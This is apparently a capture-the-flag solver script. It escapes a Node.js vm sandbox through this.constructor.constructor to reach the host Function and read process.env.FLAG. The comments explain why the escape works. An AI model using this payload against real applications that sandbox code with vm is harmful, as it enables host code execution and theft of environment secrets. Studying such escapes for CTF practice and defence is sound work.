#!/usr/bin/env python3
# vm1 solver (stdlib only). Talks over stdin/stdout to the jail.
# stdout -> jail (payload), stdin <- jail (responses). Flag line goes to stderr.
import re
import sys

# jail.js: console.log(runInNewContext(code, {}, {timeout: 1000}))
# The sandbox object {} has host Object.prototype in its chain, so
# this.constructor is host Object and this.constructor.constructor is host Function.
# Host Function("return process.env.FLAG")() reads the real environment.
PAYLOAD = 'this.constructor.constructor("return process.env.FLAG")()'

FLAG_RE = re.compile(r"[A-Za-z0-9_]+\{[^}\r\n]*\}")


def main() -> int:
    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()
    for raw in sys.stdin:
        line = raw.rstrip("\r\n")
        print("[svc] " + line, file=sys.stderr)
        m = FLAG_RE.search(line)
        if m:
            print(m.group(0), file=sys.stderr)
            return 0
    print("no flag found in service output", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
